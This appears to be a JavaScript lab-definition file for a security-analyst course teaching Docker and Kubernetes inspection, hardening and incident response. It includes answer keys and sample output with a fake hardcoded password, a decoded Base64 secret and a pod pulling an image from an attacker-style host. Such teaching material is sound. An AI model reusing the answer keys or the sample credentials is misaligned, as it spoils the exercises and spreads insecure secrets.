    { ln: 0, cap: 'Privileged: true. Danger', add: [C('a', 64, 22, '"Privileged": true', 'r')], e: [['i', 'a']] },
    { ln: 0, cap: 'docker.sock mounted: can control Docker itself', add: [C('b', 64, 50, '/var/run/docker.sock', 'r')], e: [['i', 'a'], ['i', 'b']] },
    { ln: 0, cap: 'A password in the environment', add: [C('c', 64, 78, 'DB_PASS=Winter2026!', 'a')], e: [['i', 'a'], ['i', 'b'], ['i', 'c']] }
  ] },
  task: { mode: 'sh', prompt: 'Show the full configuration of the container **web**.',
    accept: ['docker inspect web', 'docker container inspect web'],
    mistakes: [
      [/docker\s+describe/, 'describe is Kubernetes. Docker uses inspect.'],
      [/docker\s+ps/, 'ps lists containers. inspect shows one container in full.']
    ],
    hints: ['docker _______ web', 'The verb is inspect.'],
    sol: 'docker inspect web', out: '[\n  {\n    "Name": "/web",\n    "HostConfig": { "Privileged": true },\n    "Mounts": [ { "Source": "/var/run/docker.sock" } ],\n    "Config": { "Env": [ "DB_PASS=Winter2026!" ] }\n  }\n]' },
  check: [
    { q: 'Why is mounting /var/run/docker.sock into a container risky?', o: ['Whoever controls the container can control Docker and the host', 'It slows down the container', 'It hides logs'], a: 0, why: 'The Docker socket can start new privileged containers, which is a straight path to the host.' }
  ],
  soc: 'Privileged containers and mounted docker.sock are top findings in container security reviews.' },

{ id: 'dk13', topic: 'dk', week: 7, title: 'Compose files', min: 13,
  analogy: 'A Compose file is a party plan: every guest (container), what they bring (image), all started with one command.',
  learn: [
    '[[Docker Compose|A tool that starts several containers from one YAML file, compose.yaml, with docker compose up.]] describes multiple containers in one YAML file. Under `services:`, each service gets a name and an `image`.',
    'YAML from Kubernetes week 3 applies: two-space indents, `key: value`, no tabs. `docker compose up -d` starts everything.'
  ],
  steps: ['`services:`', 'Indent 2: `web:`', 'Indent 4: `image: nginx:1.27`'],
  viz: { file: 'compose.yaml', lang: 'yaml', code: ['services:', '  web:', '    image: nginx:1.27', '  db:', '    image: postgres:16'], steps: [
    { ln: 0, cap: 'services: the guest list', add: [B('s', 16, 50, 'services', 'compose.yaml', 'p')] },
    { ln: [1, 2], cap: 'web runs nginx', add: [B('w', 60, 30, 'web', 'nginx:1.27', 'b')], e: [['s', 'w']] },
    { ln: [3, 4], cap: 'db runs postgres', add: [B('d', 60, 70, 'db', 'postgres:16', 'g')], e: [['s', 'w'], ['s', 'd']] },
    { ln: -1, cap: 'docker compose up -d starts both', add: [T('n', 60, 92, 'one command')] }
  ] },
  task: { mode: 'yaml', file: 'compose.yaml', rows: 3, prompt: 'Write a Compose file with one service **web** using image **nginx:1.27**. (3 lines)',
    accept: ['services:\n  web:\n    image: nginx:1.27'],
    mistakes: [
      [/^service:/m, 'The top key is plural: services:'],
      [/\t/, 'No tabs in YAML. Use spaces.'],
      [/^web:/m, 'web goes under services:, indented two spaces.'],
      [/image\s*=/, 'YAML uses image: nginx:1.27, not =']
    ],
    hints: ['services: / web: / image: ..., each indented 2 more spaces.', 'Line 3: "    image: nginx:1.27"'],
    sol: 'services:\n  web:\n    image: nginx:1.27', out: '$ docker compose up -d\n[+] Running 1/1\n ✔ Container app-web-1  Started' },
  check: [
    { q: 'What starts every service in compose.yaml?', o: ['docker compose up', 'docker run compose', 'docker start all'], a: 0, why: 'docker compose up reads the file and starts each service. -d runs them in the background.' }
  ],
  soc: 'Many security tools (SIEM labs, sandboxes) ship as Compose files. Reading them shows exactly what will run.' },

{ id: 'dk14', topic: 'dk', week: 7, title: 'stop: contain the container', min: 11,
  analogy: 'Stopping a container is pulling the plug on one machine in the lab without throwing it away, so you can still examine it.',
  learn: [
    '`docker stop web` stops the container gracefully. It still exists, so `docker diff`, `docker logs` and `docker inspect` still work on it.',
    'In an incident that matters: you contain the threat (it stops running) but keep the evidence. `docker rm` would delete it, so don\'t remove it until the investigation is done.'
  ],
  steps: ['`docker stop`', 'Container: `web`', 'Don\'t rm yet: keep the evidence'],
  viz: { file: 'shell', lang: 'sh', code: ['docker stop web'], steps: [
    { ln: 0, cap: 'web is running a cryptominer', add: [B('c', 30, 50, 'web', 'running, 98% CPU', 'r')] },
    { ln: 0, cap: 'stop: it no longer runs', set: { c: { l: 'Exited', c: 'm' } } },
    { ln: 0, cap: 'But logs, diff and inspect still work', add: [C('a', 76, 26, 'docker logs', 'g'), C('b', 76, 50, 'docker diff', 'g'), C('d', 76, 74, 'docker inspect', 'g')], e: [['c', 'a'], ['c', 'b'], ['c', 'd']] }
  ] },
  task: { mode: 'sh', prompt: '**Stop** the container **web** without deleting it.',
    accept: ['docker stop web', 'docker container stop web'],
    mistakes: [
      [/docker\s+rm/, 'rm deletes it, and the evidence with it. Use stop.'],
      [/docker\s+kill/, 'kill works too, but it\'s abrupt. Use stop for a clean shutdown here.'],
      [/docker\s+pause/, 'pause freezes it. To end it, use stop.']
    ],
    hints: ['docker ____ web', 'The opposite of start.'],
    sol: 'docker stop web', out: 'web' },
  check: [
    { q: 'Why stop rather than rm a compromised container?', o: ['Stopping keeps the evidence for investigation', 'rm is slower', 'stop deletes the image'], a: 0, why: 'A stopped container keeps its logs and file changes. Removing it destroys them.' }
  ],
  soc: 'Contain first, preserve evidence, then clean up: the same order applies to laptops, servers and containers.' },

{ id: 'dk15', topic: 'dk', week: 8, title: 'Scanning images with Trivy', min: 12,
  analogy: 'Trivy reads a packaged meal\'s ingredient list and checks every ingredient against the recall list.',
  learn: [
    'Images contain operating system packages and libraries, and some have known [[CVEs|Common Vulnerabilities and Exposures: public IDs for known security flaws, like CVE-2024-6387.]]. [[Trivy|A free open-source scanner that lists known vulnerabilities in container images, files and code.]] lists them.',
    '`trivy image nginx:1.27` scans that image and reports each CVE with its severity. Fix critical ones first, usually by updating the base image.'
  ],
  steps: ['`trivy`', 'What to scan: `image`', 'Which one: `nginx:1.27`'],
  viz: { file: 'shell', lang: 'sh', code: ['trivy image nginx:1.27'], steps: [
    { ln: 0, cap: 'The image is layers of packages', add: [B('i', 18, 50, 'image', 'nginx:1.27', 'b')] },
    { ln: 0, cap: 'Trivy compares each package with CVE databases', add: [B('t', 52, 50, 'trivy', 'CVE lookup', 'p')], e: [['i', 't']] },
    { ln: 0, cap: 'Findings by severity', add: [C('c', 86, 26, 'CRITICAL 1', 'r'), C('h', 86, 50, 'HIGH 4', 'a'), C('m', 86, 74, 'MEDIUM 12', 'm')], e: [['i', 't'], ['t', 'c'], ['t', 'h'], ['t', 'm']] }
  ] },
  task: { mode: 'sh', prompt: 'Scan the image **nginx:1.27** with **trivy**.',
    accept: ['trivy image nginx:1.27'],
    mistakes: [
      [/trivy\s+nginx/, 'Tell Trivy what kind of thing it is: trivy image nginx:1.27'],
      [/trivy\s+scan/, 'The subcommand is image: trivy image nginx:1.27'],
      [/docker\s+scan/, 'docker scan was retired. Use trivy image.']
    ],
    hints: ['trivy ____ nginx:1.27', 'The subcommand is image.'],
    sol: 'trivy image nginx:1.27', out: 'nginx:1.27 (debian 12.8)\nTotal: 17 (CRITICAL: 1, HIGH: 4, MEDIUM: 12)\n\nlibssl3   CVE-2024-XXXX   CRITICAL   fixed in 3.0.15-1' },
  check: [
    { q: 'What\'s the usual fix for many CVEs in an image?', o: ['Rebuild on an updated base image', 'Rename the image', 'Run it as root'], a: 0, why: 'Most CVEs live in base OS packages. A newer base image includes the patched versions.' }
  ],
  soc: 'Image scanning results feed vulnerability management, and you\'ll read them when deciding how urgent a container alert is.' },

{ id: 'dk16', topic: 'dk', week: 8, title: 'Run as non-root: USER', min: 12,
  analogy: 'Running as root in a container is handing the night cleaner a master key. USER gives them a key to just the rooms they need.',
  learn: [
    'By default, processes in a container run as root. If the app is hacked, the attacker is root inside the container, a step closer to the host.',
    'Add `USER appuser` in the Dockerfile (after creating the user) so the app runs with limited rights. It\'s one line and a classic hardening finding.'
  ],
  steps: ['Create the user (done for you)', 'Switch to it: `USER appuser`', 'Every later instruction and the app run as appuser'],
  viz: { file: 'Dockerfile', lang: 'docker', code: ['FROM python:3.12-slim', 'RUN useradd -m appuser', 'USER appuser', 'CMD ["python", "/app.py"]'], steps: [
    { ln: [0, 1], cap: 'Base image, then create a normal user', add: [B('u', 20, 50, 'user', 'appuser', 'b')] },
    { ln: 2, cap: 'USER switches to it', add: [B('s', 54, 50, 'runs as', 'appuser', 'g')], e: [['u', 's']] },
    { ln: 3, cap: 'A hacked app gets appuser rights, not root', add: [C('x', 86, 50, 'not root', 'g')], e: [['u', 's'], ['s', 'x']] }
  ] },
  task: { mode: 'docker', file: 'Dockerfile', prompt: 'Write the Dockerfile line that switches to the user **appuser**.', given: 'FROM python:3.12-slim\nRUN useradd -m appuser',
    accept: ['USER appuser'],
    mistakes: [
      [/USER\s+root/i, 'That\'s the problem we\'re fixing. Switch to appuser.'],
      [/^\s*RUN\s+su/i, 'su inside RUN only affects that one step. Use the USER instruction.'],
      [/^\s*user\s*=\s*/i, 'Dockerfile instructions are INSTRUCTION value: USER appuser']
    ],
    hints: ['One instruction, one name.', 'USER _______'],
    sol: 'USER appuser', out: '$ docker run myapp whoami\nappuser' },
  check: [
    { q: 'Why run containers as a non-root user?', o: ['It limits damage if the app is hacked', 'It is faster', 'Root can\'t run Python'], a: 0, why: 'Least privilege: a compromised app gets only appuser\'s rights, which makes escaping much harder.' }
  ],
  soc: 'Containers running as root are a top finding in Checkov, Trivy and cloud security tools.' },

/* ============================ KUBERNETES 9-16 ============================ */
{ id: 'k89', topic: 'k8', week: 5, title: 'Services: a stable front door', min: 12,
  analogy: 'Pods come and go like hotel staff on shifts. A Service is the front desk number that always reaches whoever is on duty.',
  learn: [
    'Pods get new IPs every time they restart. A [[Service|A stable name and IP in Kubernetes that sends traffic to a changing group of pods.]] gives them one stable address. `kubectl get services` (or `svc`) lists them.',
    'The TYPE column matters for security: `ClusterIP` is internal only, `LoadBalancer` and `NodePort` are reachable from outside. An unexpected public service is an exposure.'
  ],
  steps: ['`kubectl get`', '`services`', 'Read TYPE and EXTERNAL-IP'],
  viz: { file: 'shell', lang: 'sh', code: ['kubectl get services'], steps: [
    { ln: 0, cap: 'Pods behind a Service', add: [N('a', 70, 22, 'pod', 'b'), N('b', 70, 50, 'pod', 'b'), N('c', 70, 78, 'pod', 'b'), B('s', 30, 50, 'Service', 'web', 'p')], e: [['s', 'a'], ['s', 'b'], ['s', 'c']] },
    { ln: 0, cap: 'One pod restarts with a new IP. The Service still works', set: { b: { l: 'new pod', c: 'g' } } },
    { ln: 0, cap: 'TYPE LoadBalancer means reachable from the internet', add: [C('t', 30, 86, 'LoadBalancer', 'a')] }
  ] },
  task: { mode: 'sh', prompt: 'List the **services** in the current namespace.',
    accept: ['kubectl get services', 'kubectl get svc', 'kubectl get service'],
    mistakes: [
      [/kubectl\s+services/, 'Add the verb: kubectl get services'],
      [/kubectl\s+get\s+pods/, 'pods lists the workloads. The front doors are services.']
    ],
    hints: ['kubectl get ________', 'The short form is svc.'],
    sol: 'kubectl get services', out: 'NAME    TYPE           CLUSTER-IP     EXTERNAL-IP     PORT(S)\nweb     LoadBalancer   10.96.12.40    203.0.113.80    80:31080/TCP\napi     ClusterIP      10.96.44.11    <none>          8080/TCP\nadmin   NodePort       10.96.70.2     <none>          8443:30443/TCP' },
  check: [
    { q: 'Which service type is reachable only inside the cluster?', o: ['ClusterIP', 'LoadBalancer', 'NodePort'], a: 0, why: 'ClusterIP gives an internal address only. The other two expose it outside.' }
  ],
  soc: 'An admin panel exposed as NodePort or LoadBalancer is exactly the kind of thing attackers scan for.' },

{ id: 'k810', topic: 'k8', week: 5, title: 'get pods -A: every namespace', min: 11,
  analogy: 'Checking one namespace is checking one floor. -A walks every floor of the building in one go.',
  learn: [
    'By default kubectl only looks at one [[namespace|A folder-like section of a cluster, from week 2. Teams and system parts each get their own.]]. `-A` (short for `--all-namespaces`) shows pods everywhere.',
    'Attackers like to hide in namespaces nobody checks, like a cryptominer pod in `kube-public`. A cluster-wide view catches it.'
  ],
  steps: ['`kubectl get pods`', 'Add `-A`', 'Scan for odd names in odd namespaces'],
  viz: { file: 'shell', lang: 'sh', code: ['kubectl get pods -A'], steps: [
    { ln: 0, cap: 'default: your apps', add: [B('a', 20, 30, 'default', 'web, api', 'b')] },
    { ln: 0, cap: 'kube-system: cluster parts', add: [B('b', 50, 30, 'kube-system', 'coredns, proxy', 'm')] },
    { ln: 0, cap: 'kube-public: a "xmrig" pod? That\'s a miner', add: [B('c', 80, 30, 'kube-public', 'xmrig-7d9', 'r')] },
    { ln: 0, cap: '-A shows every floor at once', add: [T('n', 50, 74, 'one command, whole building')] }
  ] },
  task: { mode: 'sh', prompt: 'List pods in **all namespaces**.',
    accept: ['kubectl get pods -A', 'kubectl get pods --all-namespaces', 'kubectl get po -A', 'kubectl get pod -A'],
    mistakes: [
      [/-a\b/, 'Capital A: -A'],
      [/-n\s+all/, 'There\'s no namespace called all. Use -A.']
    ],
    hints: ['kubectl get pods with one flag', 'The flag is a capital A.'],
    sol: 'kubectl get pods -A', out: 'NAMESPACE     NAME                      READY   STATUS\ndefault       web-7d4b9c                1/1     Running\nkube-system   coredns-6f6b679f8f-2xk9p  1/1     Running\nkube-public   xmrig-7d9f8               1/1     Running' },
  check: [
    { q: 'Why is a pod named xmrig suspicious?', o: ['XMRig is a well-known cryptocurrency miner', 'Names must be lowercase', 'It is in the wrong color'], a: 0, why: 'XMRig mines Monero and is the most common payload in hacked clusters.' }
  ],
  soc: 'Cryptominers are the number one attack on exposed Kubernetes clusters. kubectl get pods -A is how you spot them.' },

{ id: 'k811', topic: 'k8', week: 6, title: 'Secrets: where keys live', min: 12,
  analogy: 'Secrets are the key cabinet in each department. Listing them tells you which cabinets exist, not what\'s inside.',
  learn: [
    'Kubernetes stores passwords, tokens and keys as [[Secrets|Kubernetes objects that hold sensitive data, like database passwords, for pods to use.]]. `kubectl get secrets -n prod` lists the ones in the prod namespace.',
    'Who can read secrets is one of the most important permissions in a cluster. Use week 4\'s `auth can-i get secrets` to check, and treat any unexpected access as serious.'
  ],
  steps: ['`kubectl get secrets`', 'Namespace: `-n prod`'],
  viz: { file: 'shell', lang: 'sh', code: ['kubectl get secrets -n prod'], steps: [
    { ln: 0, cap: 'prod namespace', add: [B('n', 18, 50, 'namespace', 'prod', 'p')] },
    { ln: 0, cap: 'Its secrets: names, types, ages', add: [C('a', 60, 26, 'db-password', 'a'), C('b', 60, 50, 'api-token', 'a'), C('c', 60, 74, 'tls-cert', 'a')], e: [['n', 'a'], ['n', 'b'], ['n', 'c']] },
    { ln: 0, cap: 'Listing shows names only, not values', add: [T('t', 88, 50, 'values hidden')] }
  ] },
  task: { mode: 'sh', prompt: 'List the **secrets** in the **prod** namespace.',
    accept: ['kubectl get secrets -n prod', 'kubectl get secret -n prod', 'kubectl get secrets --namespace prod', 'kubectl -n prod get secrets'],
    mistakes: [
      [/get\s+secrets\s*$/, 'Add the namespace: -n prod'],
      [/describe/, 'describe shows details of one. To list them, use get.']
    ],
    hints: ['kubectl get secrets -n ____', 'Same -n flag as week 2.'],
    sol: 'kubectl get secrets -n prod', out: 'NAME          TYPE                DATA   AGE\ndb-password   Opaque              1      40d\napi-token     Opaque              1      12d\ntls-cert      kubernetes.io/tls   2      40d' },
  check: [
    { q: 'Why is "get secrets" a sensitive permission?', o: ['It can expose passwords and tokens', 'It deletes pods', 'It slows the cluster'], a: 0, why: 'Reading a secret reveals its value (just Base64-encoded), so it\'s a common target for attackers.' }
  ],
  soc: 'Audit logs that show someone listing or reading secrets are high-priority events in cloud SOCs.' },

{ id: 'k812', topic: 'k8', week: 6, title: 'Secrets are only Base64', min: 11,
  analogy: 'A Kubernetes secret is a note written backwards. It looks scrambled, but anyone with a mirror can read it.',
  learn: [
    'Secret values are stored [[Base64|The same reversible encoding you met with PowerShell -enc. Not encryption: anyone can decode it.]]-encoded, not encrypted. `kubectl get secret db-password -o yaml` shows the encoded value.',
    'Decode with `echo cGFzc3dvcmQxMjM= | base64 -d` on Linux, or CyberChef. That\'s why RBAC and encryption at rest matter so much for secrets.'
  ],
  steps: ['Copy the value from data:', 'Decode it from Base64', 'Read the real password'],
  viz: { file: 'secret.yaml', lang: 'yaml', code: ['kind: Secret', 'data:', '  password: cGFzc3dvcmQxMjM='], steps: [
    { ln: 2, cap: 'Looks scrambled...', add: [B('e', 18, 50, 'data', 'cGFzc3dvcmQxMjM=', 'm')] },
    { ln: 2, cap: 'base64 -d flips it back', add: [B('d', 52, 50, 'base64 -d', 'decode', 'b')], e: [['e', 'd']] },
    { ln: 2, cap: 'Plain text, and a weak password too', add: [B('p', 86, 50, 'password', 'password123', 'r')], e: [['e', 'd'], ['d', 'p']] }
  ] },
  task: { mode: 'text', prompt: 'You decoded this secret. Type the **actual password**.', given: '$ kubectl get secret db-password -n prod -o yaml\ndata:\n  password: cGFzc3dvcmQxMjM=\n\n$ echo cGFzc3dvcmQxMjM= | base64 -d\npassword123',
    accept: ['password123'],
    mistakes: [
      [/cGFzc/, 'That\'s still the encoded value. Type what base64 -d printed.'],
      [/^\s*password\s*$/i, 'That\'s the key name. The value is on the last line.']
    ],
    hints: ['Look at the output of base64 -d.', 'It\'s the last line.'],
    sol: 'password123', out: 'Finding: weak password stored in a readable secret. Rotate it and restrict get secrets.' },
  check: [
    { q: 'Is Base64 a safe way to protect a secret?', o: ['Yes, it is encryption', 'No, anyone can decode it', 'Only with a long password'], a: 1, why: 'Base64 is encoding, not encryption. Protection comes from RBAC and encryption at rest.' }
  ],
  soc: 'You\'ll see Base64 everywhere: PowerShell, secrets, email attachments, web attacks. Decoding it is a core analyst reflex.' },

{ id: 'k813', topic: 'k8', week: 7, title: 'exec into a pod', min: 12,
  analogy: 'Like docker exec, but the hotel has hundreds of rooms: kubectl exec finds the right room in the cluster and opens a door.',
  learn: [
    '`kubectl exec -it web -- sh` opens an interactive shell inside the pod `web`. The `--` separates kubectl\'s options from the command to run inside.',
    'It\'s the same tool attackers use if they steal credentials. In audit logs, a `pods/exec` event by an unusual user is a big red flag.'
  ],
  steps: ['`kubectl exec`', 'Interactive: `-it`', 'Pod: `web`', 'Separator and command: `-- sh`'],
  viz: { file: 'shell', lang: 'sh', code: ['kubectl exec -it web -- sh'], steps: [
    { ln: 0, cap: 'kubectl asks the API server', add: [B('a', 18, 50, 'API server', 'exec', 'p')] },
    { ln: 0, cap: 'The API server finds pod web on its node', add: [N('p', 56, 50, 'web', 'b')], e: [['a', 'p']] },
    { ln: 0, cap: '-- sh: a shell opens inside the pod', add: [C('s', 86, 50, '/ #', 'g')], e: [['a', 'p'], ['p', 's']] },
    { ln: -1, cap: 'Every exec is recorded in the audit log', add: [T('n', 50, 86, 'pods/exec by user=...')] }
  ] },
  task: { mode: 'sh', prompt: 'Open an **interactive** shell (**sh**) inside the pod **web**.',
    accept: ['kubectl exec -it web -- sh', 'kubectl exec -ti web -- sh', 'kubectl exec -it web -- /bin/sh', 'kubectl exec -i -t web -- sh'],
    mistakes: [
      [/exec\s+-it\s+web\s+sh/, 'Add -- before the command: kubectl exec -it web -- sh'],
      [/kubectl\s+run/, 'run creates a new pod. exec goes into an existing one.'],
      [/kubectl\s+attach/, 'attach connects to the main process. Use exec for a new shell.']
    ],
    hints: ['kubectl exec -it POD -- COMMAND', 'kubectl exec -it web -- __'],
    sol: 'kubectl exec -it web -- sh', out: '/ # ' },
  check: [
    { q: 'An audit log shows pods/exec by a service account that never did that before. What does it suggest?', o: ['Its token may be stolen', 'A normal deploy', 'Kubernetes updated'], a: 0, why: 'Unusual exec by a service account often means an attacker is using its stolen token.' }
  ],
  soc: 'Exec activity is one of the most watched events in Kubernetes detection rules.' },

{ id: 'k814', topic: 'k8', week: 7, title: 'get events: the timeline', min: 11,
  analogy: 'Events are the cluster\'s security camera timestamps: what was created, pulled, killed or failed, and when.',
  learn: [
    '`kubectl get events -n prod` lists recent happenings: pods scheduled, images pulled, containers killed, probes failing.',
    'During an incident, events help build the [[timeline|The ordered list of what happened when. The backbone of every incident report.]]: when did that odd pod appear, which image did it pull, and from where? Events are kept only about an hour by default, so grab them early.'
  ],
  steps: ['`kubectl get events`', 'Namespace: `-n prod`'],
  viz: { file: 'shell', lang: 'sh', code: ['kubectl get events -n prod'], steps: [
    { ln: 0, cap: '09:01 Scheduled pod "debug-x"', add: [C('a', 16, 30, '09:01 Scheduled', 'b')] },
    { ln: 0, cap: '09:01 Pulling image from a strange registry', add: [C('b', 50, 30, '09:01 Pulling evil.io/tools', 'r')], e: [['a', 'b']] },
    { ln: 0, cap: '09:02 Started. Now you have a timeline', add: [C('c', 84, 30, '09:02 Started', 'a')], e: [['a', 'b'], ['b', 'c']] },
    { ln: -1, cap: 'Events expire fast. Save them early', add: [T('n', 50, 74, 'default: about 1 hour')] }
  ] },
  task: { mode: 'sh', prompt: 'List recent **events** in the **prod** namespace.',
    accept: ['kubectl get events -n prod', 'kubectl get events --namespace prod', 'kubectl -n prod get events', 'kubectl get ev -n prod'],
    mistakes: [
      [/kubectl\s+events\b/, 'Add the verb: kubectl get events'],
      [/kubectl\s+logs/, 'logs shows a container\'s output. Cluster happenings are events.']
    ],
    hints: ['kubectl get ______ -n prod', 'The object is events.'],
    sol: 'kubectl get events -n prod', out: 'LAST SEEN   TYPE     REASON      OBJECT          MESSAGE\n4m          Normal   Scheduled   pod/debug-x     Successfully assigned prod/debug-x to worker-2\n4m          Normal   Pulling     pod/debug-x     Pulling image "evil.io/tools:latest"\n3m          Normal   Started     pod/debug-x     Started container debug' },
  check: [
    { q: 'Why save events early during an incident?', o: ['They expire after a short time by default', 'They get encrypted', 'kubectl deletes them when read'], a: 0, why: 'The default retention is about an hour, so evidence disappears quickly.' }
  ],
  soc: 'A pod pulling an image from an unknown registry is a high-signal event worth alerting on.' },

{ id: 'k815', topic: 'k8', week: 8, title: 'Network policies', min: 13,
  analogy: 'By default every pod can call every other pod, like an office with no internal doors. A NetworkPolicy adds doors and a guest list.',
  learn: [
    'A [[NetworkPolicy|A Kubernetes object that limits which pods can talk to which, like a firewall inside the cluster.]] limits traffic between pods. Without one, a single hacked pod can reach everything, including databases.',
    'It starts like every manifest: `apiVersion: networking.k8s.io/v1` and `kind: NetworkPolicy`. Then rules say which pods may connect in (ingress) or out (egress).'
  ],
  steps: ['Line 1: `apiVersion: networking.k8s.io/v1`', 'Line 2: `kind: NetworkPolicy`'],
  viz: { file: 'netpol.yaml', lang: 'yaml', code: ['apiVersion: networking.k8s.io/v1', 'kind: NetworkPolicy', 'metadata:', '  name: db-only-from-api', 'spec:', '  podSelector: {matchLabels: {app: db}}'], steps: [
    { ln: -1, cap: 'No policy: every pod reaches the database', add: [N('w', 16, 30, 'web', 'b'), N('a', 16, 70, 'api', 'b'), N('d', 76, 50, 'db', 'g')], e: [['w', 'd'], ['a', 'd']] },
    { ln: [0, 1], cap: 'A NetworkPolicy for the db pods', add: [C('p', 46, 86, 'NetworkPolicy', 'p')] },
    { ln: [3, 5], cap: 'Only api may connect. web is blocked', e: [['a', 'd']], add: [T('x', 46, 22, 'web -/-> db')] }
  ] },
  task: { mode: 'yaml', file: 'netpol.yaml', rows: 2, prompt: 'Write the first two lines of a NetworkPolicy: **apiVersion networking.k8s.io/v1** and **kind NetworkPolicy**.',
    accept: ['apiVersion: networking.k8s.io/v1\nkind: NetworkPolicy'],
    mistakes: [
      [/apiVersion:\s*v1\s*$/m, 'Network policies live in their own API group: networking.k8s.io/v1'],
      [/kind:\s*networkpolicy|kind:\s*Networkpolicy/, 'Kinds use capitals: NetworkPolicy'],
      [/:\S/, 'Put a space after each colon.']
    ],
    hints: ['Same two lines as the Pod manifest, different values.', 'apiVersion: networking.k8s.io/v1  /  kind: NetworkPolicy'],
    sol: 'apiVersion: networking.k8s.io/v1\nkind: NetworkPolicy', out: '$ kubectl apply -f netpol.yaml --dry-run=client\nnetworkpolicy.networking.k8s.io/db-only-from-api created (dry run)' },
  check: [
    { q: 'With no NetworkPolicies, which pods can talk to each other?', o: ['None', 'All of them', 'Only pods in kube-system'], a: 1, why: 'Kubernetes allows all pod-to-pod traffic by default. Policies are how you restrict it.' }
  ],
  soc: 'Segmentation limits lateral movement, the attacker hopping from one system to the next. You\'ll see that phrase all over SAL1.' },

{ id: 'k816', topic: 'k8', week: 8, title: 'Audit logs: who did what', min: 13,
  analogy: 'The audit log is the cluster\'s CCTV with name tags: every request, who made it, and whether it was allowed.',
  learn: [
    'The Kubernetes [[audit log|A record of every request to the Kubernetes API: who, what, which object, and the result.]] records each API request as JSON: `user.username`, `verb` (get, create, delete), `objectRef` (what was touched) and the response code.',
    'Investigations read it like any JSON log (week 7 Python!): find the verb and object you care about, then read who did it.'
  ],
  steps: ['Find the event with the action you care about', 'Read verb and objectRef', 'Read user.username: that\'s who did it'],
  viz: { file: 'audit.log', lang: 'text', code: ['{"verb":"get","objectRef":{"resource":"secrets","name":"db-password"},', ' "user":{"username":"dev-intern"},"responseStatus":{"code":200}}'], steps: [
    { ln: 0, cap: 'verb: get. Someone read something', add: [C('v', 20, 30, 'verb: get', 'b')] },
    { ln: 0, cap: 'objectRef: the db-password secret', add: [C('o', 60, 30, 'secrets/db-password', 'a')], e: [['v', 'o']] },
    { ln: 1, cap: 'user: dev-intern, and it worked (200)', add: [B('u', 40, 72, 'user', 'dev-intern', 'r')], e: [['v', 'o'], ['o', 'u']] }
  ] },
  task: { mode: 'text', prompt: 'Read the audit events. Type the **username** that **deleted** the secret.', given: '{"verb":"get","objectRef":{"resource":"pods"},"user":{"username":"ci-bot"},"responseStatus":{"code":200}}\n{"verb":"get","objectRef":{"resource":"secrets","name":"db-password"},"user":{"username":"dev-intern"},"responseStatus":{"code":200}}\n{"verb":"delete","objectRef":{"resource":"secrets","name":"db-password"},"user":{"username":"svc-backup"},"responseStatus":{"code":200}}',
    accept: ['svc-backup'],
    mistakes: [
      [/dev-intern/i, 'dev-intern READ the secret (verb get). Look for verb delete.'],
      [/ci-bot/i, 'ci-bot only listed pods. Look for verb delete on secrets.']
    ],
    hints: ['Find the line with "verb":"delete".', 'Then read its user.username.'],
    sol: 'svc-backup', out: 'Lead: why would a backup account delete secrets? Check if its token was stolen.' },
  check: [
    { q: 'Which audit field tells you WHAT action was taken?', o: ['verb', 'user.username', 'responseStatus'], a: 0, why: 'verb is the action: get, list, create, delete, and so on.' }
  ],
  soc: 'Kubernetes audit logs flow into SIEMs, and reading them is the cloud version of reading Windows Event IDs.' }
];

window.COACH.LABS.push(...L);
Object.assign(window.COACH.ROADMAP, {
  py: ['Requests: call a threat-intel API', 'Hashing files with hashlib', 'argparse: real command-line tools', 'Project: IOC extractor'],
  lx: ['tcpdump: capture traffic', 'SSH keys and authorized_keys', 'iptables and ufw', 'Linux incident response checklist'],
  tf: ['IAM policies: least privilege', 'CloudTrail logging in code', 'tfsec and policy as code', 'Drift detection'],
  dk: ['Image signing', 'Read-only containers', 'Seccomp and capabilities', 'Container incident response'],
  k8: ['RBAC roles and bindings', 'Pod security standards', 'Falco runtime alerts', 'Hunting in audit logs']
});
})();
